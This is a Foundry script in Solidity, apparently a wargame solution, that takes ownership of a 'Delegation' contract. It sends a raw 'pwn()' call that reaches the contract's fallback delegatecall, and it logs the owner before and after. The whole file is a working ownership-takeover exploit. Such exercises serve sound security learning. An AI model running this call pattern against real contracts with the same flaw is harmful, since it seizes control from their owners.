// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import {Delegation} from "../src/Delegation.sol";
import "forge-std/console.sol";

contract DelegationSolution  is Script{

    function run() public {
        Delegation delegation = Delegation(0xdFA7C1e1C7CC721fc43Ef1bD3F15a216E97BFfdd);
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(privateKey);
        console.log(delegation.owner());
        vm.startBroadcast(attacker);
        (bool success , ) = address(delegation).call(abi.encodeWithSignature("pwn()"));
        require(success, "not hacked");
        vm.stopBroadcast();
        console.log(delegation.owner());

    }
}